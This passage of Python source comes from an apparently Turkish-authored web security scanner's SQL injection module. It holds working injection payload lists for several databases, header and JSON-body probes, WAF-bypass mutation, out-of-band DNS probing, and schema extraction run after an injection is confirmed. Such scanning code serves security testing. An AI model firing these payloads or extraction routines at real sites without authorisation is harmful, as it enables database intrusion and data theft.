        for payload in self._RBA_PROBE_PAYLOADS:
            injected_url = self.inject_param(url, param_name, payload)
            diff = self._rba.analyse(baseline, injected_url, payload, timeout=12)
            if diff is None or not diff.is_reportable:
                continue

            # Avoid re-reporting what error-based scan already caught
            if diff.new_db_errors:
                db_labels = {fp.split(":")[0] for fp in diff.new_db_errors}
                self.report_finding(
                    vuln_type="SQL Injection (Differential/DB Error)",
                    url=url,
                    param=param_name,
                    payload=payload,
                    severity="High",
                    evidence=(
                        f"RBA: new DB error signature detected | "
                        f"DB: {', '.join(sorted(db_labels))} | "
                        f"{diff.evidence_summary}"
                    ),
                    detection_method="error_based",
                    confidence=self._rba.confidence_label(diff.confidence),
                    verified=diff.confidence >= 0.80,
                )
            elif diff.new_framework_errors:
                fw_labels = {fp.split(":")[1] for fp in diff.new_framework_errors if ":" in fp}
                self.report_finding(
                    vuln_type="SQL Injection (Differential/Framework Error)",
                    url=url,
                    param=param_name,
                    payload=payload,
                    severity="Medium",
                    evidence=(
                        f"RBA: framework error triggered | "
                        f"Framework: {', '.join(sorted(fw_labels))} | "
                        f"{diff.evidence_summary}"
                    ),
                    detection_method="error_based",
                    confidence=self._rba.confidence_label(diff.confidence),
                )
            elif diff.status_changed and diff.new_status == 500:
                self.report_finding(
                    vuln_type="SQL Injection (Differential/500 Error)",
                    url=url,
                    param=param_name,
                    payload=payload,
                    severity="Medium",
                    evidence=(
                        f"RBA: HTTP 500 triggered by injection | "
                        f"{diff.evidence_summary}"
                    ),
                    detection_method="error_based",
                    confidence=self._rba.confidence_label(diff.confidence),
                )
            # Stop after first reportable finding per param (one finding = one report)
            break

    _TIMING_PAYLOADS: List[Tuple[str, float, str]] = [
        ("' AND SLEEP(3)-- -",         3.0, "mysql"),
        ("'; WAITFOR DELAY '0:0:3'-- -", 3.0, "mssql"),
        ("' OR pg_sleep(3)-- -",       3.0, "postgresql"),
        ("' OR 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(99),3)-- -", 3.0, "oracle"),
        ("' AND 3=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))-- -", 3.0, "sqlite"),
    ]

    def _enhanced_timing_scan(self, url: str, param_name: str) -> None:
        """
        Statistical timing detection using TimingAnalyzer.
        Replaces ad-hoc `_verify_time_based()` for URL parameters.
        Requires 3/3 cross-validated hits above dynamic threshold.
        """
        timing_baseline = self._timing.capture_baseline(url, param_name, timeout=12)
        if timing_baseline is None:
            return

        for payload, expected_delay, db_hint in self._TIMING_PAYLOADS:
            result = self._timing.probe(
                url, param_name, payload, self.inject_param,
                baseline=timing_baseline,
                timeout=20,
                expected_delay=expected_delay,
            )
            if result and result.confirmed:
                self.report_finding(
                    vuln_type=f"SQL Injection (Time-Based, {db_hint.upper()})",
                    url=url,
                    param=param_name,
                    payload=payload,
                    severity=_sqli_severity_from_method("time_based", "high"),
                    evidence=result.evidence,
                    detection_method="time_based",
                    confidence="high",
                    verified=True,
                )
                break  # first confirmed timing hit per param is sufficient

    def _test_param_parallel(
        self,
        url: str,
        param_name: str,
        baseline_errors: set,
        time_threshold: float,
    ) -> bool:
        """Tests all payloads for one parameter using a thread pool. Returns True if vuln found."""
        def probe(payload: str) -> Optional[Dict]:
            if random.random() < 0.3:
                mutated = Mutator.mutate_sql(payload)
                curr = random.choice(mutated) if mutated else payload
            else:
                curr = payload

            injected = self.inject_param(url, param_name, curr)
            t0 = time.time()
            try:
                res = self.session.get(injected, timeout=12)
                elapsed = response_seconds(res, time.time() - t0) or 0.0
            except _requests.exceptions.Timeout as exc:
                logger.debug(f"[SQLi] Probe timed out for {injected}: {exc!r}")
                return None
            except _requests.exceptions.ConnectionError as exc:
                logger.debug(f"[SQLi] Probe connection error for {injected}: {exc!r}")
                return None
            except _requests.exceptions.RequestException as exc:
                logger.warning(f"[SQLi] Probe request failed for {injected}: {exc!r}")
                return None

            # Error-based: only flag NEW errors not seen in baseline
            new_errors = self._extract_error_fingerprints(res.text) - baseline_errors
            if new_errors:
                db = next(iter(new_errors))[0]
                return {
                    "vuln_type": "SQL Injection (Error)",
                    "url": url,
                    "param": param_name,
                    "payload": curr,
                    "evidence": f"DB: {db} — new error signature in response",
                    "detection_method": "error_based",
                    "confidence": "high",
                }

            # Time-based — first-pass flag only; cross-validate before reporting
            if self._is_time_payload(curr) and elapsed > time_threshold:
                if self._verify_time_based(url, param_name, curr, time_threshold):
                    return {
                        "vuln_type": "SQL Injection (Time-Based)",
                        "url": url,
                        "param": param_name,
                        "payload": curr,
                        "evidence": (
                            f"Time-based (cross-validated): first={elapsed:.2f}s, "
                            f"threshold={time_threshold:.2f}s"
                        ),
                        "detection_method": "time_based",
                        "confidence": "high",
                        "verified": True,
                    }
            return None

        hits = self.run_parallel_probes(probe, self.payloads, max_workers=self.MAX_WORKERS)
        for hit in hits:
            sev = _sqli_severity_from_method(
                hit.get("detection_method", ""), hit.get("confidence", "medium")
            )
            self.report_finding(severity=sev, **hit)
        return bool(hits)

    def scan_forms(self, forms: List[Dict]):
        logger.info(f"[SQLi] Scanning {len(forms)} forms...")
        for form in forms:
            if self._time_up():
                logger.info("[SQLi] Süre bütçesi doldu — kalan formlar atlandı")
                break
            action = form.get("action")
            method = (form.get("method") or "GET").upper()
            inputs = form.get("inputs", [])
            if not action or not inputs:
                continue

            skipped = {"submit", "button", "image", "reset", "file", "checkbox", "radio"}
            fuzzable = [i for i in inputs if i.get("type", "text") not in skipped]

            # Form baseline
            base_data = self.form_base_data(inputs)
            baseline_resp = self.fetch_baseline(action, method=method, data=base_data, timeout=10,
                                                form=form if form.get("source") == "spa_submit_capture" else None)
            baseline_errors: set = set()
            if baseline_resp:
                baseline_errors = self._extract_error_fingerprints(baseline_resp.text)

            # Statistically calibrated time threshold — shared cache prevents
            # redundant baseline measurement across parameters on the same form.
            time_threshold = self._get_time_threshold(action)
            payloads = self._form_payload_set()

            for inp in fuzzable:
                p_name = inp.get("name")
                if not p_name:
                    continue
                # Context-aware routing: alanı sınıflandır (username/email/redirect/
                # csrf-token/file...) ve SQLi için İLGİSİZSE atla. Örn. CSRF token'a
                # (kategori listesi boş) veya saf redirect alanına SQLi atmak hem
                # boşa istek hem token'ı bozar. Bağlam bilinmiyorsa GENERIC → test
                # edilir (asla eksik test etmez). Bu hem doğruluğu artırır hem büyük
                # sitelerde gereksiz istekleri azaltır (perf).
                if self._should_skip_param(p_name, "sqli", inp.get("value", "")):
                    logger.debug(f"[SQLi] '{p_name}' alanı SQLi için ilgisiz (context) — atlandı")
                    continue
                # Test ALL relevant inputs — never stop early; multi-param forms may
                # have several vulnerable fields (e.g. username AND password both injectable)
                self._test_form_param_parallel(
                    action, method, inputs, p_name, payloads,
                    baseline_errors, time_threshold, form=form,
                )

    def _test_form_param_parallel(
        self,
        action: str,
        method: str,
        inputs: List[Dict],
        p_name: str,
        payloads: List[str],
        baseline_errors: set,
        time_threshold: float,
        form: Optional[Dict] = None,
    ) -> bool:
        base_data = self.form_base_data(inputs)
        _captured = form if (form or {}).get("source") == "spa_submit_capture" else None

        def probe(payload: str) -> Optional[Dict]:
            form_data = dict(base_data)
            form_data[p_name] = payload
            # Submit across content types — form-encoded AND JSON for POST — so
            # SPA JSON-only auth/payment endpoints are reached and the field gets
            # the injection in the request BODY (not the URL).
            for _strat, res in self.submit_form_variants(action, form_data, method, timeout=12,
                                                         form=_captured):
                if res is None:
                    continue
                try:
                    _rtext = res.text
                except Exception as _swallowed:
                    logger.debug("%s yutuldu: %r", "scanners.sqli.probe", _swallowed)
                    continue
                try:
                    elapsed = res.elapsed.total_seconds()
                except Exception as _swallowed:
                    logger.debug("%s yutuldu: %r", "scanners.sqli.probe", _swallowed)
                    elapsed = 0.0

                new_errors = self._extract_error_fingerprints(_rtext) - baseline_errors
                if new_errors:
                    db = next(iter(new_errors))[0]
                    return {
                        "vuln_type": "SQLi (Form/Error)",
                        "url": action,
                        "param": p_name,
                        "payload": payload,
                        "evidence": f"DB: {db}",
                        "detection_method": "error_based",
                        "confidence": "high",
                    }

                if self._is_time_payload(payload) and elapsed > time_threshold:
                    # Cross-validate before reporting — prevents single-spike FPs.
                    if self._verify_time_based(action, p_name, payload, time_threshold):
                        return {
                            "vuln_type": "SQLi (Form/Time)",
                            "url": action,
                            "param": p_name,
                            "payload": payload,
                            "evidence": (
                                f"Time-based (cross-validated): first={elapsed:.2f}s, "
                                f"threshold={time_threshold:.2f}s"
                            ),
                            "detection_method": "time_based",
                            "confidence": "high",
                            "verified": True,
                        }
            return None

        hits = self.run_parallel_probes(probe, payloads, max_workers=self.MAX_WORKERS)
        for hit in hits:
            sev = _sqli_severity_from_method(
                hit.get("detection_method", ""), hit.get("confidence", "medium")
            )
            self.report_finding(severity=sev, **hit)
        return bool(hits)

    # -------------------------------------------------------------------------
    # JSON body injection
    # -------------------------------------------------------------------------

    # Lightweight set of probes used exclusively for JSON/header injection.
    # Full wordlist already covers GET/POST form params; these are targeted
    # at the common REST API patterns where injection often lives undetected.
    _SQLI_JSON_PROBES = [
        "' OR '1'='1",
        "' OR 1=1--",
        "\" OR \"1\"=\"1",
        "1' AND SLEEP(3)--",
        "1 AND 1=CONVERT(int,@@version)--",
        "1; SELECT pg_sleep(3)--",
        "' AND extractvalue(1,concat(0x7e,version()))--",
        "ws_so_' OR '1'='1",   # second-order marker
    ]

    def _scan_json_body(
        self,
        url: str,
        params: List[Tuple[str, str]],
        baseline_errors: set,
        time_threshold: float,
    ) -> None:
        """
        Re-send the same URL parameters as a JSON body (Content-Type: application/json).
        Many REST APIs accept both forms; WAFs often miss JSON-body injection.
        """
        if not params:
            return
        base_json = {k: v for k, v in params}
        for key in list(base_json.keys()):
            for payload in self._SQLI_JSON_PROBES:
                probe_json = dict(base_json)
                probe_json[key] = payload
                t0 = time.time()
                try:
                    res = self.session.post(
                        url,
                        json=probe_json,
                        headers={"Content-Type": "application/json"},
                        timeout=12,
                    )
                    elapsed = response_seconds(res, time.time() - t0) or 0.0
                except _requests.exceptions.RequestException as exc:
                    logger.debug(f"[SQLi/JSON] probe error {url}: {exc!r}")
                    continue

                new_errors = self._extract_error_fingerprints(res.text) - baseline_errors
                if new_errors:
                    db = next(iter(new_errors))[0]
                    self.report_finding(
                        vuln_type="SQL Injection (JSON Body/Error)",
                        url=url,
                        param=key,
                        payload=payload,
                        severity="High",  # Error confirms injection, not data exfil
                        evidence=f"DB: {db} — JSON body injection",
                        detection_method="json_error",
                        confidence="high",
                    )
                    break  # one finding per key is enough

                if (self._is_time_payload(payload) and elapsed > time_threshold
                        and self._confirm_time_channel(
                            url,
                            lambda p, to, _k=key: self.session.post(
                                url, json={**base_json, _k: p},
                                headers={"Content-Type": "application/json"}, timeout=to),
                            payload, time_threshold)):
                    self.report_finding(
                        vuln_type="SQL Injection (JSON Body/Time)",
                        url=url,
                        param=key,
                        payload=payload,
                        severity="Medium",  # Timing-based: weakest evidence
                        evidence=(
                            f"Response {elapsed:.2f}s > threshold {time_threshold:.2f}s "
                            f"(JSON body)"
                        ),
                        detection_method="json_time",
                        confidence="medium",
                    )
                    break

    # -------------------------------------------------------------------------
    # HTTP header injection
    # -------------------------------------------------------------------------

    _INJECTABLE_HEADERS = [
        "X-Forwarded-For",
        "X-Real-IP",
        "Referer",
        "User-Agent",
        "X-Originating-IP",
        "X-Remote-IP",
        "X-Remote-Addr",
        "X-Client-IP",
        "CF-Connecting-IP",
        "True-Client-IP",
    ]
    _HEADER_PROBES = [
        "' OR '1'='1",
        "' OR 1=1--",
        "1' AND SLEEP(3)--",
        "' AND extractvalue(1,concat(0x7e,version()))--",
        "1 AND 1=CONVERT(int,@@version)--",
    ]

    def _scan_header_injection(
        self,
        url: str,
        baseline_errors: set,
        time_threshold: float,
    ) -> None:
        """
        Inject SQLi payloads into common HTTP headers (X-Forwarded-For, Referer, etc.).
        Applications that log or DB-store request metadata are frequently vulnerable here.
        """
        for header in self._INJECTABLE_HEADERS:
            for payload in self._HEADER_PROBES:
                t0 = time.time()
                try:
                    res = self.session.get(
                        url,
                        headers={header: payload},
                        timeout=12,
                    )
                    elapsed = response_seconds(res, time.time() - t0) or 0.0
                except _requests.exceptions.RequestException as exc:
                    logger.debug(f"[SQLi/Header] probe error {url} header={header}: {exc!r}")
                    continue

                new_errors = self._extract_error_fingerprints(res.text) - baseline_errors
                if new_errors:
                    db = next(iter(new_errors))[0]
                    self.report_finding(
                        vuln_type="SQL Injection (Header/Error)",
                        url=url,
                        param=f"[Header] {header}",
                        payload=payload,
                        severity="High",  # Error confirms injection, not data exfil
                        evidence=f"DB: {db} — header injection via {header}",
                        detection_method="header_error",
                        confidence="high",
                    )
                    break

                if (self._is_time_payload(payload) and elapsed > time_threshold
                        and self._confirm_time_channel(
                            url,
                            lambda p, to, _h=header: self.session.get(url, headers={_h: p}, timeout=to),
                            payload, time_threshold)):
                    self.report_finding(
                        vuln_type="SQL Injection (Header/Time)",
                        url=url,
                        param=f"[Header] {header}",
                        payload=payload,
                        severity="Medium",  # Timing-based: weakest evidence
                        evidence=(
                            f"Response {elapsed:.2f}s > threshold {time_threshold:.2f}s "
                            f"(header: {header})"
                        ),
                        detection_method="header_time",
                        confidence="medium",
                    )
                    break

    # -------------------------------------------------------------------------
    # OS Command Injection — FAZ 6.1: CmdiScanner'a delege edildi
    # -------------------------------------------------------------------------

    # --- Adım 3 — SQLInjectionScanner eklenti metodları ---------------------

    def _run_oob_phase(self, urls: List[str]) -> None:
        """OOB DNS SQLi via interactsh OAST. Callback doğrulaması async."""
        oob_host = ""
        try:
            # Prefer the global OAST poller's registered domain (has live interactsh session)
            from websecure.core.oast import get_oast_poller, OASTClient
            _poller = get_oast_poller()
            if _poller is not None:
                _cfg = getattr(getattr(_poller, "_client", None), "cfg", None)
                _domain = getattr(_cfg, "root_domain", "") if _cfg else ""
                if _domain:
                    oob_host = _domain
                else:
                    oob_host = OASTClient().get_host()
            else:
                oob_host = OASTClient().get_host()
        except Exception as _fix_e:
            logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        if not oob_host:
            # Canlı OAST alanı yok → geri çağrı alınamaz; yük göndermek boşa istek.
            logger.info("[SQLi/OOB] Canlı OAST alanı yok — OOB SQLi adımı atlandı")
            return

        prober = OOBSQLiProber()
        for url in urls:
            if self._time_up():
                return
            parsed = urlparse(url)
            for param, _ in parse_qsl(parsed.query):
                sent = prober.probe(url, param, self.session, self.inject_param, oob_host)
                if sent:
                    # FP FIX: OOB SQLi'nin TEK kanıtı gerçek DNS/HTTP callback'idir.
                    # Eskiden payload "gönderildi" diye KOŞULSUZ olarak High bir
                    # "Pending Callback" bulgusu raporlanıyordu → vulnerable OLMAYAN
                    # her parametrede sahte SQLi false-positive (benchmark'ta
                    # safe_product bile [High] işaretlendi). Doğrulanmamış OOB ASLA
                    # vuln olarak raporlanmamalı; onaylı callback'leri global OAST
                    # poller asenkron raporlar. Burada yalnız gönderimi logla.
                    logger.info(
                        "[SQLi/OOB] OOB payloadları gönderildi (url=%s param=%s host=%s, "
                        "%d payload) — onaylı DNS callback'leri OAST poller raporlayacak.",
                        url, param, oob_host, len(sent),
                    )
                    break

    def _run_stacked_query_phase(self, urls: List[str]) -> None:
        """Stacked query (multi-statement) tespiti — time-based cross-validation."""
        prober = StackedQueryProber()
        for url in urls:
            if self._time_up():
                return
            parsed = urlparse(url)
            params = parse_qsl(parsed.query)
            if not params:
                continue
            for param, _ in params:
                result = prober.probe(url, param, self.session, self.inject_param)
                if result:
                    payload, db_hint, evidence = result
                    self.report_finding(
                        vuln_type="SQL Injection (Stacked Query)",
                        url=url,
                        param=param,
                        payload=payload,
                        severity="Critical",
                        evidence=evidence,
                        extra={"db_hint": db_hint},
                        detection_method="stacked_query",
                        verified=True,
                        confidence="high",
                    )
                    # Schema extraction fırsatı: stacked query = arbitrary SELECT
                    self._run_schema_extraction(url, param, db_hint)

    def _run_schema_extraction(self, url: str, param: str, db_hint: str = "mysql") -> None:
        """Confirmed SQLi sonrası non-destructive DB şema çıkarımı."""
        extractor = SchemaExtractor()
        schema = extractor.run_schema_extraction(url, param, self.session, self.inject_param, db_hint)
        if schema.get("tables"):
            self.report_finding(
                vuln_type="SQL Injection — DB Schema Extracted",
                url=url,
                param=param,
                payload="UNION SELECT GROUP_CONCAT(table_name)",
                severity="Critical",
                evidence=(
                    f"Tables: {schema['tables'][:10]} | "
                    f"Sensitive tables: {schema['sensitive_tables']} | "
                    f"Columns: {schema['columns']}"
                ),
                extra={"schema": schema},
                detection_method="schema_extraction",
                verified=True,
                confidence="confirmed",
            )

    def _run_adaptive_scan(self, urls: List[str]) -> None:
        """WAF-aware adaptive scanning: polyglot payloads + variant mutation."""
        mutator = AdaptivePayloadMutator()
        for url in urls:
            if self._time_up():
                return
            parsed = urlparse(url)
            params = parse_qsl(parsed.query)
            if not params:
                continue
            baseline = self.fetch_baseline(url, timeout=10)
            if not baseline:
                continue
            baseline_errors = self._extract_error_fingerprints(baseline.text)
            for param, _ in params:
                for payload in _POLYGLOT_SQLI_PAYLOADS[:15]:
                    result = mutator.send_adaptive(
                        url, self.session, param, payload, self.inject_param
                    )
                    if not result:
                        continue
                    variant, status_code, body = result
                    new_errors = self._extract_error_fingerprints(body) - baseline_errors
                    if new_errors:
                        db = next(iter(new_errors))[0]
                        self.report_finding(
                            vuln_type="SQL Injection (Adaptive/WAF Bypass)",
                            url=url,
                            param=param,
                            payload=variant,
                            severity="Critical",
                            evidence=f"WAF bypassed: {db} error via mutation — HTTP {status_code}",
                            detection_method="adaptive_waf_bypass",
                            confidence="high",
                        )
                        break

    # -------------------------------------------------------------------------
    # Second-order SQLi phase
    # -------------------------------------------------------------------------

    def _run_second_order_phase(self, urls: List[str]) -> None:
        """
        Adım 4a: Second-order (persistent) SQLi tespiti.

        Tüm URL'leri write endpoint, diğerlerini (+ kendisi) read endpoint olarak kullanır.
        Her URL'nin query parametrelerini ayrı ayrı dener.
        """
        if len(urls) < 1:
            return
        prober = SecondOrderSQLiProber()
        for i, write_url in enumerate(urls):
            if self._time_up():
                return
            parsed = urlparse(write_url)
            params = parse_qsl(parsed.query)
            if not params:
                continue
            # Read endpoints: diğer URL'ler + write URL'nin kendisi
            read_urls = [write_url] + [u for j, u in enumerate(urls) if j != i]
            for param_name, _ in params:
                result = prober.probe(
                    write_url=write_url,
                    read_urls=read_urls,
                    param=param_name,
                    session=self.session,
                    method="GET",
                )
                if result:
                    self.report_finding(
                        vuln_type="SQL Injection (Second-Order)",
                        url=write_url,
                        param=param_name,
                        payload=result.get("payload", ""),
                        severity="Critical",
                        evidence=result.get("evidence", ""),
                        extra={
                            "write_url": result.get("write_url"),
                            "read_url": result.get("read_url"),
                        },
                        detection_method="second_order_sqli",
                        verified=True,
                        confidence="confirmed",
                    )

    # -------------------------------------------------------------------------
    # Stored SQLi phase
    # -------------------------------------------------------------------------

    def _run_stored_sqli_phase(self, urls: List[str]) -> None:
        """
        Adım 4b: Stored SQLi tespiti — marker injection & reflection.

        Write endpoint'e unique marker inject eder, read endpoint'lerde
        unescaped yansımasını arar. SecondOrderSQLiProber'dan bağımsız: SQL
        hata imzası değil, marker string'inin ham yansıması aranır.
        """
        if len(urls) < 1:
            return
        prober = StoredSQLiProber()
        for i, write_url in enumerate(urls):
            if self._time_up():
                return
            parsed = urlparse(write_url)
            params = parse_qsl(parsed.query)
            if not params:
                continue
            read_urls = [write_url] + [u for j, u in enumerate(urls) if j != i]
            for param_name, _ in params:
                result = prober.probe(
                    write_url=write_url,
                    read_urls=read_urls,
                    param=param_name,
                    session=self.session,
                    method="GET",
                )
                if result:
                    self.report_finding(
                        vuln_type="SQL Injection (Stored/Reflected Marker)",
                        url=write_url,
                        param=param_name,
                        payload=result.get("payload", ""),
                        severity="High",
                        evidence=result.get("evidence", ""),
                        extra={
                            "write_url": result.get("write_url"),
                            "read_url": result.get("read_url"),
                        },
                        detection_method="stored_sqli_marker",
                        verified=True,
                        confidence="high",
                    )


def run(url, session=None, results=None, debug=False, **kwargs):
    scanner = SQLInjectionScanner(session, results, debug)
    scanner.run(url, deadline=kwargs.get("deadline"))


# =============================================================================
# ADIM 3 — SQL Injection Üst Düzey: Standalone Bileşenler
# =============================================================================


# =============================================================================
# SQLiExploiter — Full SQLi Exploitation Pipeline
# =============================================================================

